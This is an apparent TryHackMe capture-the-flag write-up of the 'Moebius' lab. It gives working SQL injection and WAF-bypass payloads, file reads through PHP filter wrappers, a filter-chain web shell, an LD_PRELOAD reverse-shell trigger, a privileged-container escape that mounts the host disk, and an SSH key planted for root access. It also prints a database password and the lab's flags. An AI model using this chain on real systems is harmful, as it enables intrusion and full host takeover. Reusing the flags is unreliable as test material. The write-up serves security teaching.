# TryHackMe — Moebius

> **WAF-Bypassed SQL Injection | LFI via PHP Filter Wrappers | Filter-Chain RCE | LD_PRELOAD Escalation | Privileged Docker Container Breakout**

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)


> An aptly-named, looping chain of vulnerabilities: a filtered SQL injection hides a *second*, nested injection that turns the application's own server-side HMAC signing into an oracle for forging arbitrary file-read requests. That LFI is escalated — without ever uploading a file — into full code execution using a PHP filter-chain gadget, then amplified into a shell via `LD_PRELOAD`. The resulting foothold lands inside a **privileged Docker container**, which is escaped by mounting the host's own disk device, ultimately pivoting into a second, sibling container's database for one final flag.

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 80)
        │
        ▼
Image gallery → SQLi in short_tag parameter (quote → syntax error)
        │
        ▼
WAF blocks raw "OR 1=1" → bypassed via quoted string literals
        │
        ▼
sqlmap dumps albums/images tables
        │
        ▼
Discover SECOND, nested injection: $id from query 1 feeds unsanitized into query 2
        │
        ▼
Hex-encode blocked strings (/, \, ;) → forge arbitrary "path" + valid server-signed hash
        │
        ▼
image.php?hash=...&path=/etc/passwd → arbitrary file read confirmed
        │
        ▼
path=php://filter/...resource=album.php|dbconfig.php → source code disclosure
        │
        ▼
Recovered $SECRET_KEY → forge hashes offline (SQLi no longer needed)
        │
        ▼
image.php's source reveals include($image_path) → LFI-to-RCE primitive
        │
        ▼
PHP filter chain generator → self-contained "<?=eval($_GET[0])?>" via php://temp
        │
        ▼
Scripted "web shell" (execute.py) using forged hash + filter chain
        │
        ▼
Download shell.so (malicious LD_PRELOAD payload) via the RCE
        │
        ▼
putenv(LD_PRELOAD) + mail() → constructor fires → reverse shell (www-data)
        │
        ▼
sudo -l → full NOPASSWD sudo → root inside a Docker container
        │
        ▼
CapEff shows full capability set → privileged container confirmed
        │
        ▼
mount /dev/nvme0n1p1 /mnt → host filesystem exposed
        │
        ▼
Plant SSH key in /mnt/root/.ssh/authorized_keys → SSH as real host root → FLAG 1
        │
        ▼
docker-compose.yml + db.env → MariaDB root password
        │
        ▼
docker exec into sibling db container → MariaDB secrets table → FLAG 2
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sC -sV -Pn 10.49.170.114
```

<img width="785" height="273" alt="1" src="https://github.com/user-attachments/assets/be2f2092-d972-4d50-adbe-aa5696e59cf3" />

**Results:**

|  Port  | Service |                       Version                        |
|--------|---------|------------------------------------------------------|
| 22/tcp |   ssh   |                     OpenSSH 8.9p1                    |
| 80/tcp |   http  | Apache httpd 2.4.62 (Debian) — title: *"Image Grid"* |

---

## 2. The Web App — Finding SQL Injection

<img width="900" height="413" alt="2-1" src="https://github.com/user-attachments/assets/4398d421-2269-45b1-9bdf-44c30690fc88" />

A simple "Cat pictures" gallery with three albums. Viewing the page source of an album reveals the underlying structure:

<img width="936" height="505" alt="2-2" src="https://github.com/user-attachments/assets/aa8253b1-80ef-4b05-a4ac-4c95c352eea4" />

```html
<!-- Short tag: cute - Album ID: 1-->
<a href="/image.php?hash=9d99cff7a7a514a7285191560fa130f146d4c1ec2bbff1bb477d37eb5d2a71c3&path=/var/www/images/cat1.jpg">
```

Each image is served through `image.php` using a **hash + path** pair — a strong hint that `hash` is some kind of integrity check meant to prevent arbitrary path tampering.

<img width="851" height="580" alt="2-3" src="https://github.com/user-attachments/assets/2d7e3cb7-52ca-423d-ac9c-b4fcb577c26d" />

### Confirming SQL injection

```
?short_tag=cute'
```

<img width="955" height="165" alt="2-4" src="https://github.com/user-attachments/assets/53664b8e-3836-4c96-ac15-a33226d134ae" />

```
Connection failed: SQLSTATE[42000]: Syntax error ... near ''cute''' at line 1
```

---

## 3. Bypassing the WAF

A naive injection attempt is blocked:

```
?short_tag=cute' OR 1=1;-- -
```

<img width="802" height="129" alt="3" src="https://github.com/user-attachments/assets/a0767aae-878e-4879-ab2d-11ab7f98a4bc" />

```
Hacking attempt
```

### Automating exploitation with sqlmap

```bash
sqlmap -u 'http://10.49.170.114/album.php?short_tag=cute' -p short_tag --risk 3 --level 5 --threads 10 --batch -D web --hex --dump
```

<img width="947" height="61" alt="4-1" src="https://github.com/user-attachments/assets/d39b3eac-a286-44e2-ae5d-608046eaeba7" />

<img width="725" height="187" alt="4-2" src="https://github.com/user-attachments/assets/f300db24-06fc-4159-b119-801d2a2c47f1" />

```
Database: web | Table: albums [3 entries]
id | name           | short_tag | description
1  | Cute cats      | cute      | Cutest cats in the world
2  | Smart cats     | smart     | So smart ...
3  | Favourite cats | fav       | My favourite ones
```

<img width="662" height="419" alt="4-3" src="https://github.com/user-attachments/assets/5af84440-7e27-4e2a-9585-2d80319e42a1" />

---

## 4. Manually Bypassing the Filter

With confirmation the DB is reachable, manual UNION-based payloads were crafted to understand exactly what the filter blocks:

<img width="820" height="311" alt="5" src="https://github.com/user-attachments/assets/948f225f-b9a3-4256-b532-ade2c28e0cab" />

<img width="940" height="826" alt="6" src="https://github.com/user-attachments/assets/abe260a6-a1a3-4528-b3c7-c6f8b6a1010e" />

Wrapping otherwise-blocked keywords **inside a quoted string literal** (so they're treated as data, not SQL syntax, by the filter) sailed straight through.

---

## 5. Discovering a Second, Nested Injection

Probing further revealed the returned "path" value in the generated image link could itself be manipulated — a second injection point downstream of the first:

```
short_tag=sornphut' UNION SELECT "0 UNION SELECT 1,2,3-- -"-- -
```

<img width="941" height="329" alt="7" src="https://github.com/user-attachments/assets/aa75075a-8548-44fa-b191-8fd02afbdc1b" />

```
short_tag=sornphut' UNION SELECT "0 UNION SELECT 1,2,'/etc/passwd'-- -"-- -
```

<img width="846" height="260" alt="7-2" src="https://github.com/user-attachments/assets/638e1366-afd1-479a-8157-2a1273b668c4" />

```
Hacking attempt
```

### Bypassing with hex-encoded strings

```sql
0x2f6574632f706173737764   -- hex for '/etc/passwd'
```

<img width="906" height="351" alt="7-3" src="https://github.com/user-attachments/assets/9186fdba-356b-4d41-bc59-d67f4a86e291" />

The server generates a link with `path=/etc/passwd` and a **matching, validly-signed hash** — meaning the hash check can be satisfied for *any* path we choose, without ever knowing the signing key.

### Reading the file

<img width="778" height="397" alt="7-4" src="https://github.com/user-attachments/assets/cf8b4aea-2fcd-4708-a56f-a4a008a316eb" />

🎯 This confirms a complete **authenticated arbitrary file read primitive**, achieved purely via a second-order SQL injection acting as an HMAC-signing oracle.

---

## 6. Dumping Application Source Code

Using a PHP filter wrapper as the injected "path" dumps the app's own source instead of a data file:

```
php://filter/convert.base64-encode/resource=album.php
```

<img width="715" height="241" alt="8" src="https://github.com/user-attachments/assets/3fdd84e8-2edf-4e5f-b538-e142f85308c8" />

<img width="912" height="343" alt="8-2" src="https://github.com/user-attachments/assets/8eb9062e-ade8-4c16-986c-598f5c2a718e" />

```bash
curl -s 'http://10.49.170.114/image.php?hash=...&path=php://filter/convert.base64-encode/resource=album.php' | base64 -d
```

<img width="930" height="696" alt="8-3" src="https://github.com/user-attachments/assets/03421556-817b-4712-b584-7c25a8a64837" />

Key findings from the source:

<img width="473" height="93" alt="8-4" src="https://github.com/user-attachments/assets/cd5381a4-bb63-49a4-a22f-d5841aad5393" />

```php
$hash = hash_hmac('sha256', $path, $SECRET_KEY);
```

This fully explains the exploitation chain: the WAF only filters `/`, `\`, and `;` in `short_tag`; the first query's returned `id` is concatenated **unsanitized** into a second raw query, giving a nested injection point; and every generated link's hash is a legitimate server-side HMAC signature over whatever `path` the (doubly-injected) query returns.

### Dumping the database config too

<img width="724" height="265" alt="9" src="https://github.com/user-attachments/assets/5bbca2af-3e2b-4486-abaa-8895245b9108" />

<img width="931" height="307" alt="9-2" src="https://github.com/user-attachments/assets/b3e63980-ff9c-42e5-90cb-8c851db2f5d1" />

```bash
curl -s '...&path=php://filter/convert.base64-encode/resource=dbconfig.php' | base64 -d
```

<img width="936" height="231" alt="9-3" src="https://github.com/user-attachments/assets/908b6d4a-23b8-4072-ab2b-ffa3d1c2b4ae" />

🔑 **Database credentials and the HMAC signing key recovered directly.**

---

## 7. Forging Hashes Offline

With `$SECRET_KEY` known, there's no further need for the SQL injection at all — hashes can be computed locally:

<img width="688" height="172" alt="10" src="https://github.com/user-attachments/assets/437efc8a-7630-4c18-991d-cda23c066553" />

### Dumping image.php's own source for good measure

```bash
python3 hash.py 'php://filter/convert.base64-encode/resource=image.php'
curl -s "http://.../image.php?hash=<forged>&path=php://filter/convert.base64-encode/resource=image.php" | base64 -d
```

<img width="941" height="835" alt="10-2" src="https://github.com/user-attachments/assets/eed41e8c-3cff-4307-9d43-b6dc65df78ac" />

`image.php` doesn't just read the file — it **`include()`s** it. Combined with forgeable hashes, this is a full **Local File Inclusion → Remote Code Execution** primitive.

---

## 8. RCE via a PHP Filter Chain (No Upload Required)

Rather than needing to plant a file anywhere, a **PHP filter chain** can be engineered so that `php://filter` itself produces arbitrary PHP source as its output, which `include()` then executes directly from a null resource (`php://temp`).

```bash
python3 ./php_filter_chain_generator.py --chain '<?=eval($_GET[0])?>'
```

<img width="945" height="647" alt="11" src="https://github.com/user-attachments/assets/979f042f-b62c-4830-a579-09cb522e680a" />

This produces a very long `convert.iconv...|convert.base64-encode|...` chain targeting `php://temp`, which decodes to the raw PHP snippet `<?=eval($_GET[0])?>` when passed through `include()`.

### Scripting the "web shell"

<img width="950" height="397" alt="11-2" src="https://github.com/user-attachments/assets/7b53249d-1459-42fe-b2ed-35dd47c89a19" />

### Executing commands

<img width="942" height="653" alt="11-3" src="https://github.com/user-attachments/assets/fb38aa11-1f16-4dd7-a429-f3497c2824cc" />

After adjusting the chain, command execution succeeded:

<img width="703" height="161" alt="12" src="https://github.com/user-attachments/assets/81fb283e-3f24-4d5d-81b1-d17f4b615e80" />

---

## 9. Escalating to a Shell with `LD_PRELOAD`

With PHP code execution confirmed, a small native payload was built to obtain a proper interactive reverse shell:

<img width="591" height="189" alt="13" src="https://github.com/user-attachments/assets/bf51140d-b0a7-4670-bd87-972574041445" />

### Downloading it onto the target via the RCE

<img width="954" height="119" alt="13-2" src="https://github.com/user-attachments/assets/b1d893a2-5961-464e-9745-066debc83c25" />

### Triggering it via `mail()`

```php
putenv('LD_PRELOAD=/tmp/shell.so');
mail('a','a','a','a');
```

<img width="596" height="26" alt="13-3" src="https://github.com/user-attachments/assets/86fad7c2-f1d9-4ce1-87c6-33b206095ab1" />

PHP's `mail()` forks and executes the system's mail transport agent — inheriting the `LD_PRELOAD` environment variable, and loading our malicious shared library's `_init()` constructor into that new process.

### Catching the shell

<img width="655" height="142" alt="13-4" src="https://github.com/user-attachments/assets/138200ef-5591-4580-90f4-3ac7b5ba64b5" />

---

## 10. Discovering Full, Unrestricted `sudo`

```bash
sudo -l
```

<img width="725" height="172" alt="14" src="https://github.com/user-attachments/assets/b277071a-a822-4fe2-82b8-2947fc5b4624" />

```bash
sudo su -
id
```

<img width="481" height="85" alt="15" src="https://github.com/user-attachments/assets/a859a9a6-7901-493f-ac0f-25d736c84ae2" />

Instant root — but the hostname (`bb28d5969dd5`) is a Docker container ID, meaning this "root" is scoped to a container, not the real host.

---

## 11. Confirming a Privileged Container

```bash
grep CapEff /proc/self/status
```

<img width="483" height="77" alt="16" src="https://github.com/user-attachments/assets/8c852ecf-c012-4cd1-81a9-abebd1703b56" />

```
CapEff: 000001ffffffffff
```

```bash
capsh --decode=000001ffffffffff
```

<img width="938" height="135" alt="16-2" src="https://github.com/user-attachments/assets/577a320e-122a-4dbc-adeb-ecdc01c1a6af" />

Every Linux capability is present, including `cap_sys_admin` — the hallmark of a **privileged Docker container**, where the usual isolation boundaries are effectively disabled.

---

## 12. Escaping the Container — Mounting the Host Disk

With `cap_sys_admin`, the container can directly mount raw block devices visible from the host:

```bash
mount /dev/nvme0n1p1 /mnt
cat /mnt/etc/hostname
```

<img width="425" height="97" alt="17" src="https://github.com/user-attachments/assets/0d042985-32f2-4f6a-8053-a7d47db4741d" />

The container now has full read/write access to the **real host's root filesystem**.

---

## 13. Planting a Root SSH Key

```bash
ssh-keygen
cat id_rsa.pub
```

<img width="846" height="513" alt="18" src="https://github.com/user-attachments/assets/22217699-0516-4da7-8fa3-2ce2a5c2933a" />

```bash
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFQQdIBqSM+pfpup2eZ37EPgeieZ/jdvIZzsdjvjgUL3 kali@kali' >> /mnt/root/.ssh/authorized_keys
```

<img width="942" height="63" alt="18-2" src="https://github.com/user-attachments/assets/97833107-1355-4f52-81e9-5959323657da" />

### SSH access as the real host's root

<img width="698" height="177" alt="19" src="https://github.com/user-attachments/assets/b8cbace6-9584-4db6-bd07-c2a3110b9dfe" />

---

## 14. Capturing the First Flag

<img width="315" height="88" alt="20" src="https://github.com/user-attachments/assets/d9d0cfcc-cb2a-40c6-b4c9-90caeb509c1f" />

🚩 **Flag:** `THM{ddb3254b89803ca177d7d11024e7935a}`

---

## 15. Pivoting into the Database Container

<img width="565" height="375" alt="21" src="https://github.com/user-attachments/assets/680c1da6-f4f3-4419-a3a9-96e33ff73d0c" />

```yaml
services:
  web:
    platform: linux/amd64
    build: ./web
    ports: ["80:80"]
    privileged: true          # <-- the root cause of the whole escape
  db:
    image: mariadb:10.11.11-jammy
    env_file: [./db/db.env]
```

```bash
cat db/db.env
```

<img width="502" height="91" alt="22" src="https://github.com/user-attachments/assets/86d247b2-821a-4303-85cf-3b6fbf00fdbb" />

```
MYSQL_ROOT_PASSWORD=gG4i8NFNkcHBwUpd
```

### Exec'ing into the sibling database container

```bash
docker container ls
docker container exec -it 8936 bash
```

<img width="946" height="130" alt="22-2" src="https://github.com/user-attachments/assets/635d08dc-6c3b-421b-ae29-07b6d163c817" />

```bash
mysql -u root -pgG4i8NFNkcHBwUpd
```

<img width="618" height="166" alt="22-3" src="https://github.com/user-attachments/assets/ef0087f0-ad47-4975-a413-f09e127cd537" />

### Finding the final flag

<img width="637" height="330" alt="23" src="https://github.com/user-attachments/assets/a8aeb343-a49c-4850-b51b-8f8063261d1a" />

🚩 **Flag:** `THM{2ba37995df993f1294e7c155ce7ef929}`

---


